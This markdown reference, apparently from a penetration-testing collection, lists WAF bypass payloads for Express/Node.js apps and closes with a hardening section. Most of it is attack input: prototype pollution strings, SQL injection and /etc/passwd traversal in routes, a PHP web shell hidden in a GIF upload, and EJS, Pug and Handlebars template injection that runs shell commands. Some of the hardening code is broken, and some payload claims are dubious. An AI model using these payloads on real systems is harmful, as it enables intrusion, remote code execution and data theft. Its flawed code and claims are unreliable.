---
id: WAF-TECH-007
title: Express.js / Node.js WAF Bypass Payloads
category: Technology-Specific Bypasses
target_framework: Express.js / Node.js
framework_versions: "Express 4.x - 5.x, Node.js 16.x - 20.x"
severity_range: Medium-Critical
---

# Express.js / Node.js WAF Bypass Payloads

## Framework-Specific Attack Surface

Express/Node.js characteristics affecting WAF bypass:
- **Middleware Chain** - Order-dependent, can be bypassed
- **Body Parsers** - `express.json()`, `express.urlencoded()`, `multer`
- **Route Parameters** - `:id`, `*`, regex routes
- **Query Parser** - `qs` library (extended parsing)
- **Prototype Pollution** - `qs` allows `__proto__`, `constructor`
- **Error Handling** - Stack traces in production
- **Template Engines** - EJS, Pug, Handlebars, Eta
- **Session/Cookie** - `express-session`, `cookie-parser`

---

## 1. Prototype Pollution

### Via `qs` Query Parser (Extended)
```bash
# Express uses qs with extended parsing by default
# app.use(express.urlencoded({ extended: true }))

# Prototype pollution via query string
GET /api/users?__proto__[isAdmin]=true
GET /api/users?constructor[prototype][isAdmin]=true
GET /api/users?constructor.prototype.isAdmin=true

# Nested pollution
GET /api/users?user[__proto__][isAdmin]=true
GET /api/users?user[constructor][prototype][isAdmin]=true

# Array pollution
GET /api/users?roles[][__proto__][isAdmin]=true
```

### Via JSON Body Parser
```bash
POST /api/users
Content-Type: application/json

{
  "__proto__": {
    "isAdmin": true
  }
}

{
  "constructor": {
    "prototype": {
      "isAdmin": true
    }
  }
}

{
  "user": {
    "constructor": {
      "prototype": {
        "isAdmin": true
      }
    }
  }
}
```

### Exploitation
```javascript
// If code later checks:
if (user.isAdmin) { ... }
// or
if (req.body.isAdmin) { ... }

// Polluted prototype makes ALL objects have isAdmin=true
```

---

## 2. Route Parameter Injection

### Path Parameter Injection
```bash
# Route: GET /users/:id
GET /users/1;drop table users--
GET /users/1 UNION SELECT * FROM users--
GET /users/1' OR '1'='1

# Route with regex: GET /users/:id(\\d+)
GET /users/1abc  # May bypass if regex not strict

# Multiple params
GET /posts/:postId/comments/:commentId
GET /posts/1;DELETE FROM posts/comments/1
```

### Wildcard / Catch-all Routes
```bash
# Route: GET /files/*
GET /files/../../etc/passwd
GET /files/..%2f..%2fetc%2fpasswd

# Route: GET /api/*/users
GET /api/admin/users
GET /api/../../admin/users
```

### Parameter Pollution (HPP)
```bash
# Express merges duplicate params
GET /api/users?id=1&id=2
// req.query.id = ['1', '2']

# Body pollution
POST /api/users
id=1&id=2

// req.body.id = ['1', '2']

# Pollution with different types
GET /api/users?id=1&id[$ne]=2
// req.query.id = { '0': '1', '$ne': '2' }
```

---

## 3. Body Parser Bypasses

### JSON Parser
```bash
# Default limit: 100kb
POST /api/data
Content-Type: application/json

# Large payload bypass
{"data": "A".repeat(1000000)}

# Nested object DoS
{"a":{"a":{"a":{"a":...}}}}

# Prototype pollution (see above)
```

### URL-encoded Parser
```bash
# Extended parsing allows nested objects
POST /api/users
Content-Type: application/x-www-form-urlencoded

user[name]=test&user[__proto__][isAdmin]=true
user[constructor][prototype][isAdmin]=true

# Array pollution
roles[]=user&roles[][__proto__][isAdmin]=true
```

### Multipart (Multer)
```bash
# File upload bypass
POST /upload
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php.jpg"
Content-Type: image/jpeg

GIF89a<?php system($_GET['cmd']); ?>
------WebKitFormBoundary

# Double extension
filename: shell.php.jpg

# Null byte (older Node)
filename: shell.php%00.jpg

# Magic bytes
Content: GIF89a<?php system($_GET['cmd']); ?>

# Path traversal in filename
filename: ../../../var/www/html/shell.php
```

---

## 4. Template Engine Injection (SSTI)

### EJS
```javascript
// Vulnerable
app.get('/render', (req, res) => {
  res.render('template', { user: req.query.name });
});

// template.ejs
<%= user %>

// Payload
?name=<%- require('child_process').execSync('id') %>
?name=<%= process.mainModule.require('child_process').execSync('id') %>
?name=<%- global.process.mainModule.require('child_process').execSync('id') %>
```

### Pug (Jade)
```pug
// Vulnerable
p= user

// Payload
- var process = global.process
- process.mainModule.require('child_process').execSync('id')
```

### Handlebars
```handlebars
{{user}}

// Payload
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.push "return require('child_process').execSync('id');"}}
      {{this.push ")"}}
      {{#each conslist}}
        {{#with (string.sub.apply 0 this)}}
          {{this}}
        {{/with}}
      {{/each}}
    {{/with}}
  {{/with}}
{{/with}}
```

---

## 5. Middleware Chain Bypass

### Order-Dependent Bypass
```javascript
// Vulnerable order
app.use(express.json());
app.use(authMiddleware);  // After body parser - body already parsed
app.use(validateMiddleware);

// If auth fails, body still parsed - prototype pollution possible
```

### Skip Middleware
```bash
# If middleware checks for specific header
GET /api/admin
X-Skip-Auth: true

# Or internal header
X-Internal-Request: true
X-Forwarded-For: 127.0.0.1
```

### Error Handler Bypass
```javascript
// If error handler exposes stack
app.use((err, req, res, next) => {
  res.status(500).json({ error: err.stack });  // Info disclosure
});

// Trigger error
GET /api/users/invalid_id
POST /api/data {invalid_json
```

---

## 6. Cookie / Session Attacks

### Signed Cookies (cookie-parser)
```javascript
app.use(cookieParser('secret'));

// If secret weak/known
// Forge signed cookie
// cookie: session=s:session_id.signature

// Brute force secret
// If secret in code/repo
```

### Session Fixation
```javascript
// express-session
app.use(session({
  secret: 'weak-secret',
  resave: false,
  saveUninitialized: true  // Creates session for unauthenticated
});

// Attacker sets session ID
// Victim uses it -> attacker shares session
```

### Cookie Injection
```bash
# If cookie values reflected
GET /page
Cookie: theme=dark<script>alert(1)</script>

# If parsed by cookie-parser
Cookie: theme=dark; __proto__[xss]=alert(1)
```

---

## 6. Express-Specific WAF Bypasses

### Cloudflare
```bash
# Cloudflare may cache static routes
GET /static/app.js
Host: evil.com

# Test middleware bypass via Cloudflare Workers
```

### ModSecurity (CRS)
```bash
# Rule 941100 (XSS) - test template injection
GET /render?name={{7*7}}

# Rule 942430 (SQLi) - test parameter pollution
GET /users?id=1&id=2

# Rule 933160 (RCE) - test prototype pollution
GET /api?__proto__[x]=1
```

### AWS WAF
```bash
# Test Express-specific paths
GET /api/users/1;cat /etc/passwd

# Body parser bypass
POST /api
Content-Type: application/json
{"__proto__":{"admin":true}}
```

---

## 7. Verification Checklist

| Test | Payload | Expected Bypass |
|------|---------|-----------------|
| Prototype Pollution (query) | `?__proto__[admin]=true` | All objects have admin=true |
| Prototype Pollution (body) | `{"__proto__":{"admin":true}}` | All objects have admin=true |
| Route Injection | `/users/1;cat /etc/passwd` | Command execution |
| HPP | `?id=1&id[$ne]=2` | MongoDB injection |
| Template Injection (EJS) | `<%= require('child_process').execSync('id') %>` | RCE |
| Template Injection (Pug) | `- require('child_process').execSync('id')` | RCE |
| Multer Upload | `shell.php.jpg` + PHP content | RCE |
| Error Stack | Invalid JSON body | Stack trace disclosure |
| Session Fixation | Set cookie, victim logs in | Session hijack |

---

## 8. Configuration Hardening (Defense)

```javascript
// app.js - Secure Express configuration

const express = require('express');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const mongoSanitize = require('express-mongo-sanitize');
const xss = require('xss-clean');
const hpp = require('hpp');
const cookieParser = require('cookie-parser');

const app = express();

// Security headers
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'"],
      styleSrc: ["'self'", "'unsafe-inline'"],
      imgSrc: ["'self'", "data:", "https:"],
      connectSrc: ["'self'"],
      fontSrc: ["'self'"],
      objectSrc: ["'none'"],
      mediaSrc: ["'self'"],
      frameSrc: ["'none'"],
    }
  },
  hsts: {
    maxAge: 31536000,
    includeSubDomains: true,
    preload: true
  },
  noSniff: true,
  xssFilter: true,
  referrerPolicy: { policy: 'strict-origin-when-cross-origin' }
});

// Disable x-powered-by
app.disable('x-powered-by');

// Rate limiting
const limiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 100, // limit each IP to 100 requests per windowMs
  message: 'Too many requests from this IP',
  standardHeaders: true,
  legacyHeaders: false,
});
app.use('/api/', limiter);

// Stricter rate limit for auth
const authLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 5,
  message: 'Too many login attempts',
});
app.use('/api/auth/login', authLimiter);
app.use('/api/auth/register', authLimiter);

// Body parsing - strict limits
app.use(express.json({ 
  limit: '10kb',
  strict: true,
  verify: (req, res, buf) => { req.rawBody = buf; }
}));
app.use(express.urlencoded({ 
  extended: false,  // Disable extended parsing to prevent prototype pollution
  limit: '10kb',
  parameterLimit: 100
}));

// Cookie parser with secret
app.use(cookieParser(process.env.COOKIE_SECRET));

// Security middlewares
app.use(mongoSanitize());  // Prevent MongoDB injection
app.use(xss());  // Sanitize user input
app.use(hpp({  // Prevent HTTP Parameter Pollution
  whitelist: ['sort', 'fields', 'page', 'limit']  // Allow these to be duplicated
}));

// Prevent prototype pollution
app.use((req, res, next) => {
  // Clean prototype pollution attempts
  const clean = (obj) => {
    if (obj && typeof obj === 'object') {
      delete obj.__proto__;
      delete obj.constructor?.prototype;
      for (const key of Object.keys(obj)) {
        if (typeof obj[key] === 'object') clean(obj[key]);
      }
    }
  };
  clean(req.body);
  clean(req.query);
  clean(req.params);
  next();
});

// Secure cookie settings
app.use(session({
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: true,           // HTTPS only
    httpOnly: true,         // No JS access
    sameSite: 'strict',     // CSRF protection
    maxAge: 24 * 60 * 60 * 1000 // 24 hours
  },
  name: 'sessionId',  // Don't use default 'connect.sid'
  genid: (req) => require('crypto').randomBytes(32).toString('hex')
}));

// Trust proxy (if behind reverse proxy)
app.set('trust proxy', 1);

// Custom middleware to detect attacks
app.use((req, res, next) => {
  // Detect prototype pollution attempts
  const suspicious = ['__proto__', 'constructor.prototype', 'constructor.prototype'];
  const check = (obj) => {
    if (!obj) return false;
    for (const key of Object.keys(obj)) {
      if (suspicious.includes(key)) return true;
      if (typeof obj[key] === 'object' && check(obj[key])) return true;
    }
    return false;
  };
  
  if (check(req.body) || check(req.query) || check(req.params)) {
    console.warn(`Attack detected from ${req.ip}:`, req.body, req.query);
    return res.status(400).json({ error: 'Invalid request' });
  }
  next();
});

// Trust proxy for rate limiting behind reverse proxy
app.set('trust proxy', 1);

// Error handling - no stack traces in production
app.use((err, req, res, next) => {
  console.error(err.stack);
  res.status(500).json({ 
    error: process.env.NODE_ENV === 'production' 
      ? 'Internal server error' 
      : err.message 
  });
});

// Secure static file serving
app.use('/static', express.static('public', {
  maxAge: '1d',
  etag: true,
  lastModified: true,
  setHeaders: (res, path) => {
    res.setHeader('X-Content-Type-Options', 'nosniff');
  }
}));

// Route-specific validation
const { body, query, param, validationResult } = require('express-validator');

app.post('/api/users',
  body('email').isEmail().normalizeEmail(),
  body('password').isLength({ min: 12 }).matches(/^(?=.*[a-z])(?=.*[A-Z])(?=.*\d)(?=.*[@$!%*?&])[A-Za-z\d@$!%*?&]/),
  body('username').trim().escape().isLength({ min: 3, max: 30 }).matches(/^[a-zA-Z0-9_]+$/),
  (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) {
      return res.status(400).json({ errors: errors.array() });
    }
    // Process...
  }
);

// Query validation
app.get('/api/users',
  query('page').optional().isInt({ min: 1 }).toInt(),
  query('limit').optional().isInt({ min: 1, max: 100 }).toInt(),
  query('sort').optional().isIn(['name', 'email', 'createdAt']),
  (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) {
      return res.status(400).json({ errors: errors.array() });
    }
    // Process...
  }
);

// Route parameter validation
app.get('/api/users/:id',
  param('id').isMongoId(),  // or isUUID(), isInt(), etc.
  (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) {
      return res.status(400).json({ errors: errors.array() });
    }
    // Process...
  }
);
```

```json
// package.json - Security dependencies
{
  "dependencies": {
    "helmet": "^7.0.0",
    "express-rate-limit": "^7.0.0",
    "express-mongo-sanitize": "^2.2.0",
    "xss-clean": "^0.1.4",
    "hpp": "^0.2.3",
    "cookie-parser": "^1.4.6",
    "express-validator": "^7.0.0",
    "express-session": "^1.17.3",
    "csurf": "^1.11.0"
  }
}
```
